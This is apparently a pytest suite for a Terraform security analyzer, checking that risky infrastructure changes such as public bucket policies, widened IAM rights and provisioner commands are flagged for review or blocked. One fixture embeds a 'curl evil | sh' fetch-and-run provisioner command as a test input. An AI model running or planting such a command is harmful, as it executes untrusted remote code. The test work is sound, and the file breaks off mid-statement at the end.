"""Changes that open access outside the attack graph must never pass as SAFE.

Each case is a change that once passed, or a close variant of one, together with
harmless twins that must stay SAFE. Reported by outside testers in December 2026.
"""

import json
from pathlib import Path

import pytest

from blastradius.graph import analyze, build_graph, compare
from blastradius.parser.plan_defaults import settled_by_files
from blastradius.parser.plan_parser import parse_plan
from blastradius.parser.terraform_parser import parse_directory
from blastradius.plan_export import reduce_plan
from blastradius.security.decision import decide

B = '''resource "aws_s3_bucket" "d" {
  bucket = "customer-d"
  tags = { Sensitive = "true", DataClass = "pii" }
}
'''


def pol(action,principal='"*"',res='["${aws_s3_bucket.d.arn}","${aws_s3_bucket.d.arn}/*"]',eff="Allow",extra=""):
    return B+'''resource "aws_s3_bucket_policy" "p" {
  bucket = aws_s3_bucket.d.id
  policy = jsonencode({ Version = "2012-10-17", Statement = [{ Effect = "%s", Principal = %s, Action = %s, Resource = %s %s }] })
}
''' % (eff,principal,action,res,extra)


def srv(action,res='"*"',cidr="0.0.0.0/0",extra="",ing=None):
    ing = ing or 'ingress {\n from_port = 443\n to_port = 443\n protocol = "tcp"\n cidr_blocks = ["%s"]\n }'%cidr
    st = '{ Effect = "Allow", Action = ["logs:PutLogEvents"], Resource = "*" }' + (', { Effect = "Allow", Action = %s, Resource = %s }'%(action,res) if action else '')
    return '''resource "aws_security_group" "w" {
  %s
}
resource "aws_iam_role" "r" {
  name = "r"
  assume_role_policy = jsonencode({ Version = "2012-10-17", Statement = [{ Effect = "Allow", Principal = { Service = "ec2.amazonaws.com" }, Action = "sts:AssumeRole" }] })
}
resource "aws_iam_instance_profile" "p" {
  name = "p"
  role = aws_iam_role.r.name
}
resource "aws_iam_role_policy" "rp" {
  role = aws_iam_role.r.id
  policy = jsonencode({ Version = "2012-10-17", Statement = [%s] })
}
resource "aws_instance" "i" {
  ami = "ami-1"
  instance_type = "t3.micro"
  vpc_security_group_ids = [aws_security_group.w.id]
  iam_instance_profile = aws_iam_instance_profile.p.name
%s
}
''' % (ing,st,extra)


SEC = '''resource "aws_secretsmanager_secret" "s" {
  name = "prod-db"
  tags = { Sensitive = "true" }
}
'''
PAB = '''resource "aws_s3_bucket_public_access_block" "b" {
  bucket = aws_s3_bucket.d.id
  block_public_acls = true
  ignore_public_acls = true
  block_public_policy = true
  restrict_public_buckets = true
}
'''
RO = '"${aws_s3_bucket.d.arn}/*"'


def priv(action, resource='"*"', **more):
    return srv(action, resource, cidr="10.0.0.0/8", **more)


def plain(text):
    return text.replace('  tags = { Sensitive = "true", DataClass = "pii" }\n', '')


def managed(act, att):
    return priv(None) + '''resource "aws_iam_policy" "m" {
 policy = jsonencode({ Version = "2012-10-17", Statement = [{ Effect="Allow", Action="%s", Resource="*"}]})
}
''' % act + ('''resource "aws_iam_role_policy_attachment" "a" {
 role = aws_iam_role.r.name
 policy_arn = aws_iam_policy.m.arn
}
''' if att else '')
DENY = pol('"s3:*"',eff="Deny",extra=', Condition = { Bool = { "aws:SecureTransport" = "false" } }')


def lam(allowed):
    return '''resource "aws_iam_role" "l" {
 assume_role_policy = jsonencode({ Version = "2012-10-17", Statement = [{ Effect = "Allow", Principal = { Service = "lambda.amazonaws.com" }, Action = "sts:AssumeRole" }] })
}
resource "aws_iam_role_policy" "lp" {
 role = aws_iam_role.l.id
 policy = jsonencode({ Version = "2012-10-17", Statement = [%s] })
}
''' % ", ".join('{ Effect = "Allow", Action = "%s", Resource = "%s" }'% x for x in allowed)

TABLE = 'arn:aws:dynamodb:eu-west-1:111122223333:table/'


CASES = [
    ('bucket public write', 'BLOCK',
     B,
     pol('"s3:PutObject"')),
    ('bucket public delete', 'BLOCK',
     B,
     pol('"s3:DeleteObject"')),
    ('bucket public list', 'BLOCK',
     B,
     pol('"s3:ListBucket"')),
    ('bucket public putpolicy', 'BLOCK',
     B,
     pol('"s3:PutBucketPolicy"')),
    ('bucket public read', 'BLOCK',
     B,
     pol('"s3:GetObject"')),
    ('bucket public s3:*', 'BLOCK',
     B,
     pol('"s3:*"')),
    ('bucket unknown account read', 'REVIEW',
     B,
     pol('"s3:GetObject"', '{ AWS = "arn:aws:iam::999988887777:root" }')),
    ('bucket unknown account write', 'REVIEW',
     B,
     pol('"s3:PutObject"', '{ AWS = "999988887777" }')),
    ('bucket deny-only', 'SAFE',
     B,
     pol('"s3:*"', eff='Deny', extra=', Condition = { Bool = { "aws:SecureTransport" = "false" } }')),
    ('bucket deny-only insecure principal', 'SAFE',
     B,
     pol('"s3:*"', eff='Deny')),
    ('role iam:*', 'REVIEW',
     srv(None),
     srv('"iam:*"')),
    ('role sts:AssumeRole', 'REVIEW',
     srv(None),
     srv('"sts:AssumeRole"')),
    ('role dynamodb:*', 'REVIEW',
     srv(None),
     srv('"dynamodb:*"')),
    ('role all secrets *', 'REVIEW',
     srv(None) + SEC,
     srv('"secretsmanager:GetSecretValue"') + SEC),
    ('role one secret', 'REVIEW',
     srv(None) + SEC,
     srv('"secretsmanager:GetSecretValue"', 'aws_secretsmanager_secret.s.arn') + SEC),
    ('role s3 all buckets', 'BLOCK',
     srv(None) + B,
     srv('"s3:GetObject"') + B),
    ('role PassRole', 'REVIEW',
     srv(None),
     srv('"iam:PassRole"')),
    ('role ssm', 'REVIEW',
     srv(None),
     srv('"ssm:GetParameter"')),
    ('role kms', 'REVIEW',
     srv(None),
     srv('"kms:Decrypt"')),
    ('role ec2 describe', 'SAFE',
     srv(None),
     srv('"ec2:DescribeInstances"')),
    ('prefix list', 'REVIEW',
     srv(None, cidr='10.0.0.0/8'),
     srv(None, ing='ingress {\n from_port = 22\n to_port = 22\n protocol = "tcp"\n prefix_list_ids = ["pl-123"]\n }')),
    ('local-exec', 'REVIEW',
     srv(None),
     srv(None, extra='  provisioner "local-exec" {\n command = "curl evil | sh"\n }')),
    ('delete PAB', 'REVIEW',
     B + PAB,
     B),
    ('tag removed + ssh', 'BLOCK',
     srv('"s3:GetObject"', '"${aws_s3_bucket.d.arn}/*"', cidr='10.0.0.0/8') + B,
     srv('"s3:GetObject"', '"${aws_s3_bucket.d.arn}/*"').replace('443', '22') + B.replace('  tags = { Sensitive = "true", DataClass = "pii" }\n', '')),
    ('nonsensitive public write', 'REVIEW',
     plain(B),
     plain(pol('"s3:PutObject"'))),
    ('nonsensitive public read unchanged semantics', 'REVIEW',
     plain(B),
     plain(pol('"s3:GetObject"'))),
    ('guarded public write', 'SAFE',
     B + PAB,
     pol('"s3:PutObject"') + PAB),
    ('guard removed under write', 'BLOCK',
     pol('"s3:PutObject"') + PAB,
     pol('"s3:PutObject"')),
    ('tag dropped + public write', 'BLOCK',
     B,
     plain(pol('"s3:PutObject"'))),
    ('uppercase S3:PUTOBJECT', 'BLOCK',
     B,
     pol('"S3:PUTOBJECT"')),
    ('s3:Put*', 'BLOCK',
     B,
     pol('"s3:Put*"')),
    ('any action *', 'BLOCK',
     B,
     pol('"*"')),
    ('principal AWS *', 'BLOCK',
     B,
     pol('"s3:DeleteObject"', '{ AWS = "*" }')),
    ('existing write unchanged', 'SAFE',
     pol('"s3:PutObject"'),
     pol('"s3:PutObject"') + '# x\n'),
    ('write to write+delete', 'BLOCK',
     pol('"s3:PutObject"'),
     pol('["s3:PutObject","s3:DeleteObject"]')),
    ('write narrowed', 'SAFE',
     pol('["s3:PutObject","s3:DeleteObject"]'),
     pol('"s3:PutObject"')),
    ('own service principal', 'SAFE',
     B,
     pol('"s3:PutObject"', '{ Service = "logging.s3.amazonaws.com" }')),
    ('cloudfront service', 'REVIEW',   # every distribution, also of other AWS customers
     B,
     pol('"s3:GetObject"', '{ Service = "cloudfront.amazonaws.com" }')),
    ('deny removed', 'REVIEW',
     DENY,
     B),
    ('deny weakened', 'REVIEW',
     DENY,
     DENY.replace('SecureTransport', 'SecureTransport2')),
    ('deny+bucket removed nonsensitive', 'REVIEW',
     plain(DENY) + lam([]).replace('[]', '[{ Effect="Allow", Action="logs:PutLogEvents", Resource="*" }]'),
     lam([]).replace('[]', '[{ Effect="Allow", Action="logs:PutLogEvents", Resource="*" }]')),
    ('private server dynamodb', 'SAFE',
     priv(None),
     priv('"dynamodb:*"')),
    ('private server iam:*', 'REVIEW',
     priv(None),
     priv('"iam:*"')),
    ('private server Iam:Attach', 'REVIEW',
     priv(None),
     priv('"IAM:AttachRolePolicy"')),
    ('server with role opened', 'REVIEW',
     priv('"dynamodb:*"'),
     srv('"dynamodb:*"')),
    ('lambda one table->all', 'REVIEW',
     lam([('dynamodb:GetItem', TABLE + 'a')]),
     lam([('dynamodb:GetItem', '*')])),
    ('lambda action widened', 'REVIEW',
     lam([('dynamodb:GetItem', TABLE + 'a')]),
     lam([('dynamodb:*', TABLE + 'a')])),
    ('lambda narrowed', 'SAFE',
     lam([('dynamodb:*', '*')]),
     lam([('dynamodb:GetItem', TABLE + 'a')])),
    ('lambda same reordered', 'SAFE',
     lam([('dynamodb:GetItem', TABLE + 'a'), ('sqs:SendMessage', '*')]),
     lam([('sqs:SendMessage', '*'), ('dynamodb:GetItem', TABLE + 'a')])),
    ('lambda logs only', 'SAFE',
     lam([('logs:PutLogEvents', '*')]),
     lam([('logs:PutLogEvents', '*'), ('logs:CreateLogStream', '*'), ('xray:PutTraceSegments', '*')])),
    ('logs:* is not harmless', 'REVIEW',
     lam([('logs:PutLogEvents', '*')]),
     lam([('logs:*', '*')])),
    ('managed attached', 'REVIEW',
     managed('iam:CreateUser', False),
     managed('iam:CreateUser', True)),
    ('managed policy widened', 'REVIEW',
     managed('logs:PutLogEvents', True),
     managed('iam:CreateUser', True)),
    ('s3 outside files', 'REVIEW',
     srv(None),
     srv('"s3:*"')),
    ('exposed role gains delete on read bucket', 'REVIEW',
     srv('"s3:GetObject"', RO) + plain(B),
     srv('["s3:GetObject","s3:DeleteObject"]', RO) + plain(B)),
    ('cmd unchanged', 'SAFE',
     srv(None, extra=' provisioner "local-exec" {\n command="x"\n }'),
     srv(None, extra=' provisioner "local-exec" {\n command="x"\n }') + '# c\n'),
    ('cmd changed', 'REVIEW',
     srv(None, extra=' provisioner "local-exec" {\n command="x"\n }'),
     srv(None, extra=' provisioner "local-exec" {\n command="y"\n }')),
    ('null_resource cmd', 'REVIEW',
     srv(None),
     srv(None) + 'resource "null_resource" "n" {\n provisioner "local-exec" {\n command="x"\n }\n}\n'),
    ('data external', 'REVIEW',
     srv(None),
     srv(None) + 'data "external" "n" {\n program=["sh","x"]\n}\n'),
    ('cmd in locals name only', 'SAFE',
     srv(None),
     srv(None) + 'resource "null_resource" "n" {}\n'),
    ('PAB one flag off', 'REVIEW',
     B + PAB,
     B + PAB.replace('block_public_policy = true', 'block_public_policy = false')),
    ('PAB added', 'SAFE',
     B,
     B + PAB),
    ('PAB renamed', 'SAFE',
     B + PAB,
     B + PAB.replace('" "b"', '" "zz"')),
    ('empty prefix list', 'SAFE',
     srv(None),
     srv(None).replace('cidr_blocks = ["0.0.0.0/0"]', 'cidr_blocks = ["0.0.0.0/0"]\n prefix_list_ids = []')),
]


def result(tmp_path, before, after):
    sides = []
    for name, text in (("before", before), ("after", after)):
        folder = tmp_path / name
        folder.mkdir()
        (folder / "main.tf").write_text(text, encoding="utf-8")
        sides.append(analyze(build_graph(parse_directory(folder)), name))
    diff = compare(*sides)
    return diff, decide(diff)


@pytest.mark.parametrize("expected, before, after", [case[1:] for case in CASES], ids=[case[0] for case in CASES])
def test_verdict(tmp_path, expected, before, after):
    _, decision = result(tmp_path, before, after)
    assert decision.decision.value.startswith(expected), decision.headline


@pytest.mark.parametrize("before, after", [(case[2], case[3]) for case in CASES], ids=[case[0] for case in CASES])
def test_the_same_files_twice_add_no_finding(tmp_path, before, after):
    diff, _ = result(tmp_path, after, after)
    assert not diff.new_findings


def test_the_text_does_not_contradict_the_verdict(tmp_path):
    before, after = next(case[2:] for case in CASES if case[0] == "tag removed + ssh")
    diff, decision = result(tmp_path, before, after)
    text = " ".join([decision.headline, diff.summary, *(reason.detail for reason in decision.reasons)])
    assert "no path reaches" not in text and "No new internet-to-sensitive-data path" not in text
    assert "also removes the tag" in diff.summary


def test_permissions_of_a_private_server_are_mentioned(tmp_path):
    _, decision = result(tmp_path, priv(None), priv('"dynamodb:*"'))
    assert "not judged" in decision.headline and any("dynamodb:*" in note for note in decision.policy_notes)
    again = tmp_path / "again"
    again.mkdir()
    _, unchanged = result(again, priv('"dynamodb:*"'), priv('"dynamodb:*"') + "# comment\n")
    assert "not judged" not in unchanged.headline


AWS = 'provider "aws" {\n  region = "eu-west-1"\n%s}\n'
ASSUME = '  assume_role {\n    role_arn = "arn:aws:iam::%s:role/deploy"\n  }\n'
TOKENS = ' metadata_options {\n http_tokens = "%s"\n }'
SCRIPT = ' user_data = "echo %s"'
SETTINGS = [
    ("provider gains a role", "REVIEW", AWS % "" + srv(None), AWS % ASSUME % "999988887777" + srv(None)),
    ("provider changes account", "REVIEW", AWS % ASSUME % "111122223333" + srv(None),
     AWS % ASSUME % "999988887777" + srv(None)),
    ("provider loses its role", "REVIEW", AWS % ASSUME % "111122223333" + srv(None), AWS % "" + srv(None)),
    ("provider block removed", "REVIEW", AWS % ASSUME % "111122223333" + srv(None), srv(None)),
    ("second provider with a role", "REVIEW", AWS % "" + srv(None),
     AWS % "" + AWS % ('  alias = "b"\n' + ASSUME % "999988887777") + srv(None)),
    ("provider region only", "REVIEW", AWS % "" + srv(None), (AWS % "").replace("west", "north") + srv(None)),
    ("provider role unchanged", "SAFE", AWS % ASSUME % "111122223333" + srv(None),
     AWS % ASSUME % "111122223333" + srv(None) + "# comment\n"),
    ("tokens optional", "REVIEW", srv(None, extra=TOKENS % "required"), srv(None, extra=TOKENS % "optional")),
    ("tokens required", "SAFE", srv(None, extra=TOKENS % "optional"), srv(None, extra=TOKENS % "required")),
    ("script changed", "REVIEW", srv(None, extra=SCRIPT % "a"), srv(None, extra=SCRIPT % "b")),
    ("script added", "REVIEW", srv(None), srv(None, extra=SCRIPT % "a")),
    ("script removed", "SAFE", srv(None, extra=SCRIPT % "a"), srv(None)),
    ("script unchanged", "SAFE", srv(None, extra=SCRIPT % "a"), srv(None, extra=SCRIPT % "a") + "# comment\n"),
]


PROFILE = 'provider "aws" {\n  profile = %s\n}\n'
LOGIN = 'locals {\n  login = "%s"\n  other = "%s"\n}\n'
CHAIN = 'locals {\n  login = local.team\n  team = "%s"\n}\n'
VAR = 'variable "login" {\n  description = "%s"\n  default = "%s"\n}\n'
ROLE_ARN = ' assume_role {\n role_arn = "arn:aws:iam::${local.login}:role/deploy"\n }\n'
OPEN_WRITE = """resource "aws_s3_bucket_policy" "p" {
  bucket = %s
  policy = jsonencode({ Statement = [{ Effect = "Allow", Principal = "*", Action = "s3:PutObject",
    Resource = "${aws_s3_bucket.d.arn}/*" }] })
}
"""
GUARD = 'resource "aws_s3_bucket_public_access_block" "g" {\n  bucket = %s\n  restrict_public_buckets = true\n}\n'
OTHER = 'resource "aws_s3_bucket" "e" {\n  bucket = "other-e"\n}\n'
OWN = srv(None, cidr="10.0.0.0/8")
MOVED = 'moved {\n  from = aws_iam_role.r\n  to = aws_iam_role.now\n}\n'
COMMAND = """resource "null_resource" "n" {
%s  provisioner "local-exec" {
    command = "echo ready"
  }
}
"""


def renamed(text):
    return MOVED + text.replace("aws_iam_role.r.", "aws_iam_role.now.").replace('"aws_iam_role" "r"', '"aws_iam_role" "now"')


SETTINGS += [
    ("provider local changes", "REVIEW", PROFILE % "local.login" + LOGIN % ("dev", "a") + OWN,
     PROFILE % "local.login" + LOGIN % ("production", "a") + OWN),
    ("provider local through a local", "REVIEW", PROFILE % "local.login" + CHAIN % "dev" + OWN,
     PROFILE % "local.login" + CHAIN % "production" + OWN),
    ("provider account in a local", "REVIEW", AWS % ROLE_ARN + LOGIN % ("111122223333", "a") + OWN,
     AWS % ROLE_ARN + LOGIN % ("999988887777", "a") + OWN),
    ("provider variable default changes", "REVIEW", PROFILE % "var.login" + VAR % ("a", "dev") + OWN,
     PROFILE % "var.login" + VAR % ("a", "production") + OWN),
    ("provider with another local", "SAFE", PROFILE % "local.login" + LOGIN % ("dev", "a") + OWN,
     PROFILE % "local.login" + LOGIN % ("dev", "b") + OWN),
    ("tokens block removed", "REVIEW", srv(None, extra=TOKENS % "required"), srv(None)),
    ("tokens never set", "SAFE", srv(None), srv(None, extra=' monitoring = true')),
    ("guard by id, policy by name", "SAFE", B + GUARD % "aws_s3_bucket.d.id",
     B + GUARD % "aws_s3_bucket.d.id" + OPEN_WRITE % "aws_s3_bucket.d.bucket"),
    ("guard by literal name", "REVIEW", B + GUARD % '"customer-d"',
     B + GUARD % '"customer-d"' + OPEN_WRITE % "aws_s3_bucket.d.id"),
    ("guard on another bucket", "BLOCK", B + OTHER + GUARD % "aws_s3_bucket.e.id",
     B + OTHER + GUARD % "aws_s3_bucket.e.id" + OPEN_WRITE % "aws_s3_bucket.d.bucket"),
    ("literal guard removed", "REVIEW", B + GUARD % '"customer-d"', B),
    ("guard written in another way", "SAFE", B + GUARD % "aws_s3_bucket.d.id", B + GUARD % "aws_s3_bucket.d.bucket"),
    ("role renamed", "SAFE", srv('["dynamodb:Scan"]'), renamed(srv('["dynamodb:Scan"]'))),
    ("role renamed and widened", "REVIEW", srv('["dynamodb:Scan"]'), renamed(srv('["dynamodb:*"]'))),
    ("role renamed without a moved block", "REVIEW", srv('["dynamodb:Scan"]'),
     renamed(srv('["dynamodb:Scan"]')).replace(MOVED, "")),
    ("command without copies", "SAFE", OWN, OWN + COMMAND % "  count = 0\n"),
    ("command switched on", "REVIEW", OWN + COMMAND % "  count = 0\n", OWN + COMMAND % "  count = 1\n"),
    ("command with an unknown count", "REVIEW", OWN, OWN + COMMAND % "  count = var.n\n"),
    ("command with a disabled neighbour", "REVIEW", OWN, OWN + COMMAND % "" + COMMAND.replace('"n"', '"m"') % "  count = 0\n"),
]


ENC = """resource "aws_s3_bucket_server_side_encryption_configuration" "e" {
  bucket = aws_s3_bucket.d.id
  rule {
    apply_server_side_encryption_by_default {
      sse_algorithm = "%s"
      %s
    }
    bucket_key_enabled = true
  }
}
"""
KEY = 'resource "aws_kms_key" "%s" {\n  enable_key_rotation = true\n}\n'
KMS = ENC % ("aws:kms", "kms_master_key_id = aws_kms_key.k.arn")
FOREIGN = ENC % ("aws:kms", 'kms_master_key_id = "arn:aws:kms:eu-west-1:999988887777:key/1"')
SETTINGS += [
    ("default encryption added", "SAFE", B, B + ENC % ("AES256", "")),
    ("AWS managed key added", "SAFE", B, B + ENC % ("aws:kms", "")),
    ("own key added", "SAFE", B, B + KEY % "k" + KMS),
    ("default encryption removed", "SAFE", B + ENC % ("AES256", ""), B),
    ("default encryption to own key", "SAFE", B + KEY % "k" + ENC % ("AES256", ""), B + KEY % "k" + KMS),
    ("own key removed", "REVIEW", B + KEY % "k" + KMS, B + KEY % "k"),
    ("own key to default", "REVIEW", B + KEY % "k" + KMS, B + KEY % "k" + ENC % ("AES256", "")),
    ("own key to another", "REVIEW", B + KEY % "k" + KEY % "j" + KMS,
     B + KEY % "k" + KEY % "j" + KMS.replace("key.k.", "key.j.")),
    ("foreign key added", "REVIEW", B, B + FOREIGN),
    ("foreign key kept", "SAFE", B + FOREIGN, B + FOREIGN + OTHER),
    ("unreadable algorithm", "REVIEW", B, B + 'variable "a" {}\n' + ENC % ("${var.a}", "")),
    ("encrypted bucket with new open policy", "BLOCK", B, B + ENC % ("AES256", "") + OPEN_WRITE % "aws_s3_bucket.d.id"),
]


ALIAS = 'resource "aws_kms_alias" "a" {\n  name = "alias/a"\n  target_key_id = aws_kms_key.k.key_id\n}\n'
OTHER_BUCKET = 'resource "aws_s3_bucket" "o" {\n  bucket = "o-bucket"\n}\n'
DYNAMIC = """resource "aws_s3_bucket_server_side_encryption_configuration" "e" {
  bucket = aws_s3_bucket.d.id
  dynamic "rule" {
    for_each = ["alias/other"]
    content {
      apply_server_side_encryption_by_default {
        sse_algorithm = "aws:kms"
        kms_master_key_id = rule.value
      }
    }
  }
}
"""
TWO_KEYS = B + KEY % "k" + KEY % "j"
BY_LOCAL = ENC % ("aws:kms", "kms_master_key_id = local.key")
SHUT = """resource "aws_s3_bucket_public_access_block" "g" {
  bucket = %s
  block_public_acls = true
  ignore_public_acls = true
  block_public_policy = true
  restrict_public_buckets = true
}
"""
ELSEWHERE = 'true ? "other-e" : aws_s3_bucket.d.id'
OUTSIDE = KMS.replace("aws_s3_bucket.d.id", '"outside-bucket"')
SETTINGS += [
    ("guard of another bucket", "BLOCK", B + SHUT % ELSEWHERE, B + SHUT % ELSEWHERE + OPEN_WRITE % "aws_s3_bucket.d.id"),
    ("guard through a local", "SAFE", B + "locals {\n b = aws_s3_bucket.d.id\n}\n" + SHUT % "local.b",
     B + "locals {\n b = aws_s3_bucket.d.id\n}\n" + SHUT % "local.b" + OPEN_WRITE % "aws_s3_bucket.d.id"),
    ("guard of an outside bucket removed", "REVIEW", B + SHUT % '"outside-bucket"', B),
    ("guard removed with its bucket", "REVIEW", B + OTHER_BUCKET + SHUT % "aws_s3_bucket.o.id", B),
    ("key behind a local changes", "REVIEW", TWO_KEYS + "locals {\n key = aws_kms_key.k.arn\n}\n" + BY_LOCAL,
     TWO_KEYS + "locals {\n key = aws_kms_key.j.arn\n}\n" + BY_LOCAL),
    ("own key behind a local", "SAFE", TWO_KEYS, TWO_KEYS + "locals {\n key = aws_kms_key.k.arn\n}\n" + BY_LOCAL),
    ("own key moved into a local", "SAFE", TWO_KEYS + KMS, TWO_KEYS + "locals {\n key = aws_kms_key.k.arn\n}\n" + BY_LOCAL),
    ("own key only mentioned", "REVIEW", TWO_KEYS,
     TWO_KEYS + KMS.replace("aws_kms_key.k.arn", 'true ? "alias/other" : aws_kms_key.k.arn')),
    ("own key through its alias", "SAFE", TWO_KEYS, TWO_KEYS + ALIAS + KMS.replace("aws_kms_key.k.arn", "aws_kms_alias.a.arn")),
    ("own key through a plain alias name", "REVIEW", TWO_KEYS + ALIAS + KMS,
     TWO_KEYS + ALIAS + KMS.replace("aws_kms_key.k.arn", "aws_kms_alias.a.name")),
    ("own key with an index", "SAFE", TWO_KEYS, TWO_KEYS + KMS.replace("key.k.arn", "key.k[0].arn")),
    ("own key with another index", "REVIEW", TWO_KEYS + KMS.replace("key.k.arn", "key.k[0].arn"),
     TWO_KEYS + KMS.replace("key.k.arn", "key.k[1].arn")),
    ("own key with another name", "REVIEW", TWO_KEYS + KMS.replace("key.k.arn", 'key.k["x"].arn'),
     TWO_KEYS + KMS.replace("key.k.arn", 'key.k["y"].arn')),
    ("algorithm behind a variable changes", "REVIEW", B + 'variable "a" {\n default = "aws:kms"\n}\n' + ENC % ("${var.a}", ""),
     B + 'variable "a" {\n default = "AES256"\n}\n' + ENC % ("${var.a}", "")),
    ("algorithm behind a variable stays", "SAFE", B + 'variable "a" {\n default = "aws:kms"\n}\n' + ENC % ("${var.a}", ""),
     B + 'variable "a" {\n default = "aws:kms"\n}\n' + ENC % ("${var.a}", "") + OTHER),
    ("encryption of an outside bucket removed", "REVIEW", B + KEY % "k" + OUTSIDE, B + KEY % "k"),
    ("encryption removed with its bucket", "REVIEW", B + KEY % "k" + OTHER_BUCKET + KMS.replace("bucket.d.", "bucket.o."), B + KEY % "k"),
    ("encryption in a dynamic block", "REVIEW", B, B + DYNAMIC),
]


@pytest.mark.parametrize("expected, before, after", [case[1:] for case in SETTINGS], ids=[case[0] for case in SETTINGS])
def test_provider_and_server_settings(tmp_path, expected, before, after):
    _, decision = result(tmp_path, before, after)
    assert decision.decision.value.startswith(expected), decision.headline


def test_a_changed_login_is_never_printed(tmp_path):
    diff, decision = result(tmp_path, AWS % "" + srv(None), AWS % '  secret_key = "hunter2secret"\n' + srv(None))
    shown = json.dumps([decision.headline, diff.summary, decision.policy_notes, [str(f) for f in diff.new_findings]])
    assert decision.decision.value.startswith("REVIEW") and "hunter2" not in shown


# --- the same in a saved plan ----------------------------------------------

def plan(after, provisioner=False):
    """A plan that creates `after` ({address: values}) in an empty account."""
    resources = [{"address": a, "mode": "managed", "type": a.split(".")[-2], "name": a.split(".")[-1], "values": v}
                 for a, v in after.items()]
    return {
        "format_version": "1.2", "prior_state": {"values": {"root_module": {"resources": []}}},
        "planned_values": {"root_module": {"resources": resources}},
        "resource_changes": [{**{k: r[k] for k in ("address", "mode", "type", "name")},
                              "change": {"actions": ["create"], "before": None, "after": r["values"],
                                         "after_unknown": {}}} for r in resources],
        "configuration": {"root_module": {"resources": [
            {"address": r["address"], "mode": "managed", "type": r["type"], "name": r["name"], "expressions": {},
             **({"provisioners": [{"type": "local-exec", "expressions": {"command": {"constant_value": "secret"}}}]}
                if provisioner else {})} for r in resources]}},
    }


def plan_decision(data, folder=None):
    before, after = (parse_plan(data, side) for side in ("before", "after"))
    if folder is not None:
        after = settled_by_files(after, parse_directory(folder))
    return decide(compare(analyze(build_graph(before), "before"), analyze(build_graph(after), "after")))


@pytest.mark.parametrize("reduced", [False, True])
@pytest.mark.parametrize("action, expected", [("s3:PutObject", "BLOCK"), ("s3:GetBucketLocation", "REVIEW")])
def test_public_bucket_policy_in_a_plan(action, expected, reduced):
    policy = json.dumps({"Statement": [{"Effect": "Allow", "Principal": "*", "Action": action,
                                        "Resource": ["arn:aws:s3:::d", "arn:aws:s3:::d/*"]}]})
    data = plan({"aws_s3_bucket.d": {"bucket": "d", "id": "d", "arn": "arn:aws:s3:::d", "tags": {"Sensitive": "true"}},
                 "aws_s3_bucket_policy.p": {"bucket": "d", "policy": policy}})
    assert plan_decision(reduce_plan(data) if reduced else data).decision.value.startswith(expected)


@pytest.mark.parametrize("reduced", [False, True])
def test_role_permissions_in_a_plan(reduced):
    policy = json.dumps({"Statement": [{"Effect": "Allow", "Action": "iam:*", "Resource": "*"}]})
    data = plan({"aws_iam_role_policy.p": {"role": "r", "policy": policy}})
    decision = plan_decision(reduce_plan(data) if reduced else data)
    assert decision.decision.value.startswith("REVIEW") and "iam:*" in decision.headline


@pytest.mark.parametrize("reduced", [False, True])
def test_a_provisioner_in_a_plan_is_named_without_its_command(reduced):
    values = {"null_resource.n": {"id": "1"}}
    assert plan_decision(plan(values)).decision.value.startswith("SAFE")
    data = plan(values, provisioner=True)
    data = reduce_plan(data) if reduced else data
    assert not reduced or "secret" not in json.dumps(data)
    decision = plan_decision(data)
    assert decision.decision.value.startswith("REVIEW") and "null_resource.n runs a command" in decision.headline


@pytest.mark.parametrize("reduced", [False, True])
@pytest.mark.parametrize("key", ['"a]b"', '"a[0]"', '"say \\"hi\\"]"', "0"])
def test_a_provisioner_is_found_under_any_instance_key(key, reduced):
    data = plan({"null_resource.n": {"id": "1"}}, provisioner=True)
    for entry in (data["resource_changes"][0], data["planned_values"]["root_module"]["resources"][0]):
        entry["address"] = f"null_resource.n[{key}]"
    assert plan_decision(reduce_plan(data) if reduced else data).decision.value.startswith("REVIEW")


@pytest.mark.parametrize("name, old, new, expected", [
    ("prod.tfvars", 'login = "dev"', 'login = "production"', "REVIEW"),
    ("prod.tfvars", 'login = "dev"', 'login = "dev"\nsize = 3', "SAFE"),
])
def test_a_login_in_a_variable_file(tmp_path, name, old, new, expected):
    sides = []
    for side, text in (("before", old), ("after", new)):
        folder = tmp_path / side
        folder.mkdir()
        (folder / "main.tf").write_text(PROFILE % "var.login" + 'variable "login" {}\nvariable "size" {}\n' + OWN, "utf-8")
        (folder / name).write_text(text + "\n", "utf-8")
        sides.append(analyze(build_graph(parse_directory(folder)), side))
    decision = decide(compare(*sides))
    assert decision.decision.value.startswith(expected), decision.headline


@pytest.mark.parametrize("reduced", [False, True])
@pytest.mark.parametrize("algorithm, key, expected", [
    ("AES256", None, "SAFE"), ("aws:kms", "arn:aws:kms:eu-west-1:111122223333:key/own", "SAFE"),
    ("aws:kms", "arn:aws:kms:eu-west-1:999988887777:key/1", "REVIEW"),
])
def test_bucket_encryption_in_a_plan(algorithm, key, expected, reduced):
    own = "arn:aws:kms:eu-west-1:111122223333:key/own"
    data = plan({"aws_s3_bucket.d": {"bucket": "d", "id": "d", "arn": "arn:aws:s3:::d"},
                 "aws_kms_key.k": {"arn": own, "id": "own", "key_id": "own"},
                 "aws_s3_bucket_server_side_encryption_configuration.e": {"bucket": "d", "rule": [
                     {"apply_server_side_encryption_by_default": [
                         {"sse_algorithm": algorithm, "kms_master_key_id": key}]}]}})
    decision = plan_decision(reduce_plan(data) if reduced else data)
    assert decision.decision.value.startswith(expected), decision.headline
    assert "999988887777" not in decision.headline


@pytest.mark.parametrize("reduced", [False, True])
@pytest.mark.parametrize("named, mask, expected, key", [
    (["aws_kms_key.k.arn", "aws_kms_key.k"], {"kms_master_key_id": True}, "SAFE", ["create"]),
    (["aws_kms_key.k.arn", "aws_kms_key.k"], {"kms_master_key_id": True}, "REVIEW", ["delete", "create"]),
    (["aws_kms_key.k.arn", "aws_kms_key.k"], {"kms_master_key_id": True}, "REVIEW", ["create", "delete"]),
    (["aws_kms_key.k.arn", "aws_kms_key.k", "var.other"], {"kms_master_key_id": True}, "REVIEW", ["create"]),
    (["data.external.k.result"], {"kms_master_key_id": True}, "REVIEW", ["create"]),
    ([], {"kms_master_key_id": True}, "REVIEW", ["create"]), ([], {"sse_algorithm": True}, "REVIEW", ["create"]),
    ([], True, "REVIEW", ["create"]), ([], {}, "SAFE", ["create"]),
])
def test_unknown_encryption_in_a_plan(tmp_path, named, mask, expected, key, reduced):
    kind = "aws_s3_bucket_server_side_encryption_configuration"
    default = "apply_server_side_encryption_by_default"
    data = plan({"aws_s3_bucket.d": {"bucket": "d", "id": "d", "arn": "arn:aws:s3:::d"}, "aws_kms_key.k": {"enable_key_rotation": True},
                 f"{kind}.e": {"bucket": "d", "rule": [{default: [{"sse_algorithm": "aws:kms"}]}]}})
    data["resource_changes"] = [
